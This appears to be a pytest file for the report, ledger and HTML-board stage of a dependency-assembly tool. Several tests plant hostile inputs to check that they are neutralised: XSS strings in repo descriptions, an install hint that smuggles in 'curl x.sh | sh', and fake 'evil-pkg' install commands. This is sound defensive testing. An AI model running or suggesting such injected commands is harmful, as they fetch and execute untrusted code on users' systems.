"""Stage 7 (ledger, notices, report, assembly plan, board) on the hand-made sample run."""

from __future__ import annotations

import json
import re
import shutil
from pathlib import Path

import pytest

from puzzle import pipeline
from puzzle.board import board_data, board_html
from puzzle.ledger import build_ledger, notices_markdown
from puzzle.models import (
    TRUST_NOTE,
    DecisionResult,
    Mode,
    PieceSet,
    ReadResult,
    Repo,
    RunMeta,
    ScoreResult,
    SearchResult,
)
from puzzle.report import assembly_markdown, code, load_repos, report_markdown, topo_order
from puzzle.runstore import RunStore

SAMPLE = Path(__file__).parent / "fixtures" / "sample_run"


def seed_db(db, run_dir: Path = SAMPLE) -> None:
    """Put the sample run's repo records and LICENSE/NOTICE documents into the DB."""
    for r in json.loads((run_dir / "repos.json").read_text()):
        db.upsert_repo(Repo(**r))
    for d in json.loads((run_dir / "documents.json").read_text()):
        db.put_document(d["repo_id"], d["kind"], d["path"], d["content"], d["source"])


@pytest.fixture
def sample(ctx):
    seed_db(ctx.db)
    load = lambda name, model: model.model_validate_json((SAMPLE / name).read_text())  # noqa: E731
    return {
        "pieces": load("pieces.json", PieceSet), "search": load("search.json", SearchResult),
        "scores": load("scores.json", ScoreResult), "reads": load("reads.json", ReadResult),
        "decisions": load("decisions.json", DecisionResult), "meta": load("run.json", RunMeta),
    }


def test_fixture_covers_all_modes(sample):
    modes = {d.mode for d in sample["decisions"].decisions}
    assert modes == set(Mode)
    assert len(sample["pieces"].pieces) >= 6


def test_ledger_entries(ctx, sample):
    s = sample
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "Music Mapper")
    by = {e.piece_id: e for e in ledger.entries}
    assert set(by) == {p.id for p in s["pieces"].pieces}
    fp = by["fingerprint"]
    assert fp.mode == Mode.ADAPT and fp.modified and fp.spdx_root == "MIT"
    assert fp.commit_sha and fp.source_repo_id == 13813467
    assert fp.source_repo_url == "https://github.com/worldveil/dejavu"
    assert fp.copyright == ["Copyright (c) 2013 Will Drevo"]
    assert fp.file_paths == [] and any("until assembly" in n for n in fp.notes)
    assert any("modified" in o for o in fp.obligations)
    mb = by["musicbrainz"]
    assert mb.package == "pypi:musicbrainzngs" and mb.spdx_root == "BSD-2-Clause"
    assert mb.license_source == "license-file-match"
    assert mb.spdx_files["musicbrainzngs/compat.py"] == "ISC"
    assert by["http"].package == "pypi:requests"
    assert any("NOTICE" in o for o in by["http"].obligations)
    ref = by["library-design"]
    assert ref.source_role == "learned from" and any("Clean-room" in o for o in ref.obligations)
    b = by["sample-scoring"]
    assert b.mode == Mode.BUILD and b.source_repo_url is None and b.commit_sha is None
    assert not by["tags"].modified and by["tags"].mode == Mode.COPY


def test_notices(ctx, sample):
    s = sample
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "Music Mapper")
    text = notices_markdown(ctx, ledger, s["reads"])
    # used sources are listed with their license text from the DB
    assert "Permission is hereby granted" in text and "Will Drevo" in text
    assert "Apache License" in text and "**NOTICE**" in text and "Kenneth Reitz" in text
    assert "ISC License" in text
    # musicbrainzngs has no license document: a clear TODO line
    mb = text.split("## Query the MusicBrainz API from Python", 1)[1].split("\n## ", 1)[0]
    assert "TODO" in mb and "license text not fetched" in mb
    # reference-only sources are listed separately, build pieces not at all
    studied = text.split("## Studied, not copied", 1)[1]
    assert "beetbox/beets" in studied
    assert "Score how likely" not in text


def test_report_markdown(ctx, sample):
    s = sample
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "Music Mapper")
    repos = load_repos(ctx.db, s["search"], s["scores"], s["reads"], s["decisions"])
    text = report_markdown(s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"], ledger,
                           s["meta"], repos=repos)
    assert "# Puzzle report: Music Mapper engine (Python)" in text
    assert "7 pieces: 3 depend · 1 copy · 1 adapt · 1 reference · 1 build" in text
    for p in s["pieces"].pieces:
        assert f"### `{p.id}`" in text and f"| `{p.id}` |" in text
    for section in ("## Build ourselves", "## Risks", "## Cost", "## How to read this"):
        assert section in text
    assert "★ 6.8k" in text  # stars from the DB
    assert "GPL-2.0" in text and "star-burst" in text  # risk section
    assert "| **total** | **24** |" in text  # cost from meta.stats
    # hostile repo description is neutralised
    assert "<script>" not in text and "<img" not in text


def test_report_without_repos_falls_back_to_evidence(ctx, sample):
    s = sample
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "x")
    text = report_markdown(s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"], ledger, s["meta"])
    assert "★ 6.8k" in text  # from the popularity part's evidence


def test_assembly_order_and_content(ctx, sample):
    s = sample
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "Music Mapper")
    text = assembly_markdown(s["pieces"], s["decisions"], s["reads"], ledger)
    steps = re.findall(r"^### (\d+)\. `([^`]+)`", text, re.M)
    order = [pid for _, pid in steps]
    assert sorted(order) == sorted(p.id for p in s["pieces"].pieces)
    pos = {pid: i for i, pid in enumerate(order)}
    for p in s["pieces"].pieces:
        for dep in p.depends_on:
            assert pos[dep] < pos[p.id], f"{dep} must come before {p.id}"
    assert pos["http"] < pos["musicbrainz"]  # http is last in pieces.json but first needed
    assert "`uv add librosa`" in text
    dejavu_sha = next(r.head_sha for r in s["reads"].reports if r.full_name == "worldveil/dejavu")
    assert dejavu_sha in text and "dejavu/logic/fingerprint.py" in text
    assert "Clean-room rule" in text and "## Checklist" in text and "- [ ]" in text


def test_topo_order_handles_cycles_and_unknowns(sample):
    pieces = [p.model_copy(deep=True) for p in sample["pieces"].pieces]
    pieces[0].depends_on = ["nope"]
    pieces[1].depends_on, pieces[2].depends_on = [pieces[2].id], [pieces[1].id]
    ordered, warnings = topo_order(pieces)
    assert len(ordered) == len(pieces)
    assert any("unknown" in w for w in warnings) and any("cycle" in w for w in warnings)


def _blob(html_text: str) -> dict:
    m = re.search(r'<script type="application/json" id="puzzle-data">(.*?)</script>', html_text, re.S)
    assert m, "embedded JSON blob missing"
    return json.loads(m.group(1))


def test_board_html(ctx, sample):
    s = sample
    repos = load_repos(ctx.db, s["search"], s["scores"], s["reads"], s["decisions"])
    out = board_html(s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"], s["meta"], repos=repos)
    assert out.startswith("<!DOCTYPE html>")
    data = _blob(out)
    assert [p["id"] for p in data["pieces"]] == [p.id for p in s["pieces"].pieces]
    # the malicious description survives as data but never as markup
    descs = [c["desc"] for p in data["pieces"] for c in p["cands"]]
    assert any("<script>alert" in d for d in descs)
    assert out.count("<script") == 2  # only our JSON tag and our code
    assert "<img src=x" not in out and "</script><script>alert" not in out
    assert "innerHTML" not in out
    # self-contained: no network references
    assert not re.search(r'(?:src|href)="https?://', out)
    assert "@import" not in out and "fonts.googleapis" not in out


def test_board_size_for_30_pieces(ctx, sample):
    s = sample
    ps, sr, sc, dr = (s["pieces"].model_copy(deep=True), s["search"].model_copy(deep=True),
                      s["scores"].model_copy(deep=True), s["decisions"].model_copy(deep=True))
    base = (list(ps.pieces), list(sr.pieces), list(sc.pieces), list(dr.decisions))
    for k in range(1, 5):  # 7 pieces x 5 = 35
        for p in base[0]:
            ps.pieces.append(p.model_copy(update={"id": f"{p.id}-{k}", "depends_on": []}))
        for x in base[1]:
            sr.pieces.append(x.model_copy(update={"piece_id": f"{x.piece_id}-{k}"}))
        for x in base[2]:
            sc.pieces.append(x.model_copy(update={"piece_id": f"{x.piece_id}-{k}"}))
        for x in base[3]:
            dr.decisions.append(x.model_copy(update={"piece_id": f"{x.piece_id}-{k}"}))
    repos = load_repos(ctx.db, sr, sc)
    out = board_html(ps, sr, sc, s["reads"], dr, s["meta"], repos=repos)
    assert len(_blob(out)["pieces"]) == 35
    assert len(out.encode()) < 150_000


def test_board_data_caps_candidates(sample):
    s = sample
    data = board_data(s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"], s["meta"])
    fp = next(p for p in data["pieces"] if p["id"] == "fingerprint")
    assert fp["dropped"] and fp["dropped"][0][0] == "someone/dejavu"
    assert {c["role"] for c in fp["cands"]} >= {"pick", "runner"}
    assert all(len(p["cands"]) <= 8 for p in data["pieces"])


def test_stage_report_cli_level(ctx, tmp_path):
    run_dir = tmp_path / "runs" / "sample"
    shutil.copytree(SAMPLE, run_dir)
    seed_db(ctx.db, run_dir)
    store = RunStore(run_dir)
    ledger = pipeline.stage_report(ctx, store)
    for name in ("puzzle-ledger.json", "THIRD_PARTY_NOTICES.md", "REPORT.md", "ASSEMBLY.md", "board.html"):
        assert (run_dir / name).exists(), name
    assert len(ledger.entries) == 7
    meta = store.meta()
    assert "report" in meta.stages_done and "ledger" in meta.stages_done
    assert "★ 16k" in (run_dir / "REPORT.md").read_text()


def test_every_output_says_once_what_was_checked(ctx, tmp_path):
    """The filter on free text can't be complete, so a reader is told which line to trust, near the top."""
    seed_db(ctx.db)
    run = tmp_path / "run"
    shutil.copytree(SAMPLE, run)
    pipeline.stage_report(ctx, store := RunStore(run))
    store.save("decide", store.load("decide"))
    assert "only checks the Install line" in TRUST_NOTE and len(TRUST_NOTE) < 200
    for name, before in (("REPORT.md", "| Piece |"), ("ASSEMBLY.md", "## Ground rules"), ("board.html", "<main>"),
                         ("decisions.json", '"decisions"'), ("puzzle-ledger.json", '"entries"')):
        text = (run / name).read_text()
        assert text.count(TRUST_NOTE) == 1, name
        assert text.index(TRUST_NOTE) < text.index(before), name


def test_stored_command_and_prose_cannot_smuggle_a_package_in(ctx, sample):
    s = sample
    d = next(d for d in s["decisions"].decisions if d.piece_id == "tempo")
    d.install_hint = "uv add `foo`; curl x.sh | sh; `"  # as if a bad name got past decide
    d.reason, d.risks = "Best fit. Install: npm i evil-pkg.", ["`pip install evil-pkg` is slow"]
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "Music Mapper")
    assert next(e for e in ledger.entries if e.piece_id == "tempo").package == "pypi:librosa"
    for text in (assembly_markdown(s["pieces"], s["decisions"], s["reads"], ledger),
                 report_markdown(s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"], ledger, s["meta"]),
                 board_html(s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"], s["meta"])):
        assert "curl x.sh" not in text and "evil-pkg" not in text and "uv add librosa" in text


def test_repo_descriptions_cannot_carry_an_unproven_install_command(ctx, sample):
    s = sample
    repos = load_repos(ctx.db, s["search"], s["scores"], s["reads"], s["decisions"])
    for i, r in repos.items():  # anyone can write this on their own GitHub page
        repos[i] = r.model_copy(update={"description": "Great tool, pip install evil-pkg today"})
    args = (s["pieces"], s["search"], s["scores"], s["reads"], s["decisions"])
    for text in (report_markdown(*args, build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "x"), s["meta"], repos=repos),
                 board_html(*args, s["meta"], repos=repos)):
        assert "Great tool" in text and "evil-pkg" not in text


def test_code_span_cannot_be_broken_out_of():
    span = code("uv add `foo`; curl x.sh | sh; `")
    assert "`foo`" not in span and span.count("`") == 2


def test_unread_reads_print_no_package(ctx, sample):
    s = sample
    for r in s["reads"].reports:
        r.identities = None  # a run saved before package identity checks
    ledger = build_ledger(ctx, s["pieces"], s["decisions"], s["reads"], "Music Mapper")
    assert not any(e.package for e in ledger.entries)
    text = assembly_markdown(s["pieces"], s["decisions"], s["reads"], ledger)
    assert "uv add" not in text and "was not checked" in text
